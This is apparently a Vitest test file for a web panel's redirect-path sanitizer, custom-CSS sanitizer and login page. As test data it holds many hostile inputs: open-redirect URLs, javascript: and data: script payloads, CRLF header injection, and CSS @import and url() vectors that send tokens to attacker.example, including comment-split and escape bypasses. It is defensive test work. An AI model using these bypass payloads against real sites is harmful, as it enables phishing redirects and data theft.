import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { act, fireEvent, render, screen, waitFor } from '@testing-library/react'
import { sanitizeRedirectPath } from '@/lib/safe-redirect'
import { sanitizeCustomCss } from '@/lib/sanitize-css'
import { BrandingStyles } from '@/components/branding-styles'
import { useRuntimeSettingsStore } from '@/stores/runtime-settings'
import { useAuthStore } from '@/stores/auth'
import { useConnectionStore } from '@/stores/connection'
import { renderWithProviders } from '../utils/render'
import { testUser } from '../utils/fixtures'
import { getTestMocks } from '../vitest.mocks'

vi.mock('@/components/providers', () => ({
  useAuthReady: () => ({ isReady: true }),
}))

vi.mock('next/image', () => ({
  default: (props: Record<string, unknown>) => (
    // eslint-disable-next-line @next/next/no-img-element
    <img alt={String(props.alt ?? '')} src={String(props.src ?? '')} />
  ),
}))

import LoginPage from '@/app/login/page'

describe('sanitizeRedirectPath (Open Redirect hardening)', () => {
  it('accepts valid relative same-origin paths including query and hash', () => {
    expect(sanitizeRedirectPath('/servers')).toBe('/servers')
    expect(sanitizeRedirectPath('/servers/srv-1?tab=console#bottom')).toBe(
      '/servers/srv-1?tab=console#bottom',
    )
    expect(sanitizeRedirectPath('/docs/api')).toBe('/docs/api')
    expect(sanitizeRedirectPath('/')).toBe('/')
  })

  it('rejects protocol-relative, backslash, external URLs, script schemes, control chars, and login loops', () => {
    const blocked = [
      null,
      undefined,
      '',
      '   ',
      '//evil.example/phish',
      '///evil.example/phish',
      '/\\evil.example/phish',
      '/servers\\evil',
      'https://evil.example/login',
      'http://evil.example',
      'javascript:alert(1)',
      'data:text/html,<script>alert(1)</script>',
      '/servers\r\nLocation: https://evil.example',
      '/servers\nfoo',
      '/servers\x00bar',
      '/servers\x7fbar',
      'servers/relative-no-slash',
      '/login',
      '/login?redirect=/dashboard',
      '/login/callback',
    ]

    for (const candidate of blocked) {
      expect(sanitizeRedirectPath(candidate)).toBe('/dashboard')
    }
    expect(sanitizeRedirectPath('//evil.example', '/home')).toBe('/home')
  })
})

describe('sanitizeCustomCss (CSS injection & exfiltration hardening)', () => {
  it('preserves benign CSS rules, media queries, variables, and local relative/fragment URLs', () => {
    expect(sanitizeCustomCss('.custom-rule { color: red; }')).toBe('.custom-rule { color: red; }')
    const safeCss = [
      ':root { --brand-gap: 8px; }',
      '@media (max-width: 768px) { .card { background: url("/brand/pattern.svg"); clip-path: url(#mask-1); } }',
    ].join('\n')
    expect(sanitizeCustomCss(safeCss)).toBe(safeCss)
  })

  it('blocks style-tag breakouts, script tags, and HTML comments', () => {
    const payload = '.a { color: blue; }</style><script>alert(1)</script></STYLE ><!-- comment -->'
    const sanitized = sanitizeCustomCss(payload)
    expect(sanitized.toLowerCase()).not.toContain('</style')
    expect(sanitized.toLowerCase()).not.toContain('<script')
    expect(sanitized).not.toContain('<!--')
    expect(sanitized).toContain('.a { color: blue; }')
  })

  it('blocks @import rules including comment-split and CSS escape bypasses', () => {
    const payloads = [
      '@import url("https://attacker.example/steal.css"); .ok { color: green; }',
      '@IMPORT "https://attacker.example/x.css";',
      '@im/*bypass*/port url("https://attacker.example/x.css");',
      '@\\69mport "https://attacker.example/x.css";',
    ]

    for (const payload of payloads) {
      const result = sanitizeCustomCss(payload)
      expect(result.toLowerCase()).not.toContain('@import')
      expect(result.toLowerCase()).not.toContain('attacker.example')
    }
    expect(sanitizeCustomCss(payloads[0]!)).toBe('.ok { color: green; }')
  })

  it('blocks expression(), javascript:, vbscript:, behavior:, and -moz-binding:', () => {
    const payload = [
      '.x { width: expression(alert(1)); }',
      '.y { width: expr/*split*/ession(document.cookie); }',
      '.z { background: javascript:alert(1); color: vbscript:msgbox(1); }',
      '.b { behavior: url(/x.htc); -moz-binding: url(/x.xml#a); color: red; }',
    ].join('\n')

    const result = sanitizeCustomCss(payload)
    expect(result.toLowerCase()).not.toContain('expression(')
    expect(result.toLowerCase()).not.toContain('javascript:')
    expect(result.toLowerCase()).not.toContain('vbscript:')
    expect(result.toLowerCase()).not.toContain('behavior:')
    expect(result.toLowerCase()).not.toContain('-moz-binding:')
    expect(result).toContain('color: red;')
  })

  it('blocks external http(s), protocol-relative //, data:, and obfuscated url() exfiltration vectors', () => {
    const vectors = [
      '.a { background-image: url(https://attacker.example/leak?token=1); }',
      '.b { background-image: url("http://attacker.example/leak"); }',
      ".c { background-image: url('//attacker.example/leak'); }",
      '.d { background-image: url(javascript:alert(1)); }',
      '.e { background-image: url(data:image/svg+xml,<svg/>); }',
      '.f { background-image: u/*split*/rl(https://attacker.example/leak); }',
      '.g { background-image: \\75rl(https://attacker.example/leak); }',
      '.h { background-image: url("\\68ttps://attacker.example/leak"); }',
    ]

    for (const vector of vectors) {
      const result = sanitizeCustomCss(vector)
      expect(result.toLowerCase()).not.toContain('attacker.example')
      expect(result.toLowerCase()).not.toContain('javascript:')
      expect(result.toLowerCase()).not.toContain('data:')
      expect(result).toContain('none')
    }
  })

  it('blocks HTML-breakout token reassembly and image-set()/src() raw-string URL bypasses', () => {
    const bypasses = [
      '.a { background: u<style>rl("https://evil.example/leak"); }',
      '.b { background: u-->rl("https://evil.example/leak"); }',
      '@im<!--x-->port "https://cdn.jsdelivr.net/npm/evil/x.css"; .ok { color: red; }',
      '<sty<style>le>.c { background: u<scr<script>ipt>rl("https://evil.example/nested"); }',
      '.d { background-image: image-set("https://evil.example/a.png" 1x); }',
      '.e { background-image: -webkit-image-set("https://evil.example/b.png" 1x); }',
      '.f { background-image: image-set(url("https://evil.example/c.png") 1x); }',
      '.g { background-image: src("https://evil.example/d.png"); }',
      '.h { background-image: cross-fade("https://evil.example/e.png", "https://evil.example/f.png"); }',
    ]

    for (const vector of bypasses) {
      const result = sanitizeCustomCss(vector)
      expect(result.toLowerCase()).not.toContain('evil.example')
      expect(result.toLowerCase()).not.toContain('cdn.jsdelivr.net')
      expect(result.toLowerCase()).not.toContain('@import')
      expect(result.toLowerCase()).not.toContain('<style')
      expect(result.toLowerCase()).not.toContain('<script')
    }

    // Safe local image-set() with valid MIME type remains allowed.
    const safeImageSet = '.brand { background-image: image-set("/brand/a.png" 1x, "/brand/b.png" 2x type("image/png")); }'
    expect(sanitizeCustomCss(safeImageSet)).toBe(safeImageSet)
  })

  it('handles empty input, unterminated comments, NUL bytes, escape edge cases, and long input linearly', () => {
    expect(sanitizeCustomCss('')).toBe('')
    expect(sanitizeCustomCss('/* unterminated')).toBe('')
    expect(sanitizeCustomCss('.a { color: r\0ed; }')).toBe('.a { color: red; }')

    // Escaped quotes inside string literals remain intact
    expect(sanitizeCustomCss('.a { content: "hi \\"/*still*/\\""; }')).toBe(
      '.a { content: "hi \\"/*still*/\\""; }',
    )

    // Unterminated HTML comment, standalone -->, and unterminated <script tag
    expect(sanitizeCustomCss('<!-- hidden')).toBe('')
    expect(sanitizeCustomCss('--> .ok { color: red; }')).toBe('.ok { color: red; }')
    expect(sanitizeCustomCss('<script src="x"')).toBe('')

    // Nested parens & quoted parens inside expression()
    expect(sanitizeCustomCss('.e { width: expression(foo(")" + bar(1))); color: blue; }')).toContain(
      'color: blue;',
    )

    // @import with parens/quotes/newline termination, and behavior terminating at }
    expect(sanitizeCustomCss('@import url("a\\"b.css")\n.after { display: block; }')).toBe(
      '.after { display: block; }',
    )
    expect(sanitizeCustomCss('.x { behavior: url(/bad.htc) }')).toBe('.x { }')

    // Out-of-range hex escape, empty/control-char/unclosed url(), and non-keyword identifiers
    expect(sanitizeCustomCss('.u { background: url(\\110000); }')).toBe('.u { background: none; }')
    expect(sanitizeCustomCss('.u { background: url(""); }')).toBe('.u { background: none; }')
    expect(sanitizeCustomCss('.u { background: url("/ok\x01"); }')).toBe('.u { background: none; }')
    expect(sanitizeCustomCss('.u { background: url(https://evil.example')).toBe(
      '.u { background: none',
    )
    expect(sanitizeCustomCss('.id { --my-url: 1; --myjavascript: 2; }')).toBe(
      '.id { --my-url: 1; --myjavascript: 2; }',
    )
    expect(sanitizeCustomCss('.k { background: \\69 mport-safe; }')).toContain('mport-safe')
    expect(sanitizeCustomCss('.k { width: expression-safe(1); }')).toBe('.k { width: expression-safe(1); }')
    expect(sanitizeCustomCss('.k { background: url-safe(1); }')).toBe('.k { background: url-safe(1); }')
    expect(sanitizeCustomCss('.k { behavior-custom: 1; javascript-custom: 2; }')).toBe(
      '.k { behavior-custom: 1; javascript-custom: 2; }',
    )

    const large = '.rule { color: blue; }\n'.repeat(500)
    const result = sanitizeCustomCss(large)
    expect(result.length).toBeGreaterThan(5000)
  })
})

describe('BrandingStyles CSS sanitization integration', () => {
  afterEach(() => {
    document.getElementById('aelion-custom-css')?.remove()
  })

  it('sanitizes customCss before writing to the style element and removes empty sanitized results', () => {
    const defaultSettings = useRuntimeSettingsStore.getState().settings
    useRuntimeSettingsStore.setState({
      isReady: true,
      settings: {
        ...defaultSettings,
        branding: {
          ...defaultSettings.branding,
          customCss: '@import "https://evil.example/a.css"; .safe { opacity: 1; }',
        },
      },
    })

    const { rerender } = render(<BrandingStyles />)
    const styleEl = document.getElementById('aelion-custom-css')
    expect(styleEl).not.toBeNull()
    expect(styleEl?.textContent).toBe('.safe { opacity: 1; }')

    act(() => {
      const curr = useRuntimeSettingsStore.getState().settings
      useRuntimeSettingsStore.setState({
        settings: {
          ...curr,
          branding: {
            ...curr.branding,
            customCss: '@import "https://evil.example/only-malicious.css";',
          },
        },
      })
    })
    rerender(<BrandingStyles />)
    expect(document.getElementById('aelion-custom-css')).toBeNull()
  })
})

describe('LoginPage open-redirect defense and forgot-password UX', () => {
  const { apiMocks, navigationMocks } = getTestMocks()

  beforeEach(() => {
    vi.clearAllMocks()
    navigationMocks.searchParams = new URLSearchParams()
    useAuthStore.setState({
      user: null,
      accessToken: null,
      sessionId: null,
      accessTokenExpiresAt: null,
      refreshTokenExpiresAt: null,
      isAuthenticated: false,
      isHydrated: true,
      requiresTwoFactorSetup: false,
    })
    useConnectionStore.setState({
      status: 'connected',
      consecutiveFailures: 0,
      errorMessage: null,
    })
    apiMocks.get.mockResolvedValue({ data: { data: { setupRequired: false } } })
  })

  it('falls back to /dashboard for malicious redirect/returnUrl values and accepts safe returnUrl', async () => {
    navigationMocks.searchParams = new URLSearchParams('redirect=//evil.example/phish')
    apiMocks.post.mockResolvedValueOnce({
      data: {
        data: {
          user: testUser,
          accessToken: 'tok-safe',
          sessionId: 'sess-1',
        },
      },
    })

    const { unmount } = renderWithProviders(<LoginPage />)
    expect(await screen.findByRole('button', { name: /Sign In/i })).toBeInTheDocument()
    // Should NOT show redirect banner for malicious external destination
    expect(screen.queryByText(/evil\.example/i)).not.toBeInTheDocument()

    fireEvent.change(screen.getByLabelText(/Username or email/i), { target: { value: 'tester' } })
    fireEvent.change(screen.getByLabelText(/^Password$/i), { target: { value: 'Secret123!' } })
    fireEvent.click(screen.getByRole('button', { name: /Sign In/i }))

    await waitFor(() => {
      expect(navigationMocks.push).toHaveBeenCalledWith('/dashboard')
    })
    unmount()

    // Accepts valid relative returnUrl param
    useAuthStore.setState({ isAuthenticated: false, user: null, accessToken: null })
    navigationMocks.searchParams = new URLSearchParams('returnUrl=/nodes')
    apiMocks.post.mockResolvedValueOnce({
      data: {
        data: {
          user: testUser,
          accessToken: 'tok-safe-2',
          sessionId: 'sess-2',
        },
      },
    })

    renderWithProviders(<LoginPage />)
    expect(await screen.findByText('Nodes')).toBeInTheDocument()
    fireEvent.change(screen.getByLabelText(/Username or email/i), { target: { value: 'tester' } })
    fireEvent.change(screen.getByLabelText(/^Password$/i), { target: { value: 'Secret123!' } })
    fireEvent.click(screen.getByRole('button', { name: /Sign In/i }))

    await waitFor(() => {
      expect(navigationMocks.push).toHaveBeenCalledWith('/nodes')
    })
  })

  it('replaces dead /forgot-password link with an inline administrator reset note', async () => {
    renderWithProviders(<LoginPage />)
    const forgotBtn = await screen.findByRole('button', { name: /Forgot password\?/i })
    expect(document.querySelector('a[href="/forgot-password"]')).toBeNull()

    fireEvent.click(forgotBtn)
    expect(
      screen.getByText(/Password resets are handled by your panel administrator/i),
    ).toBeInTheDocument()
  })
})
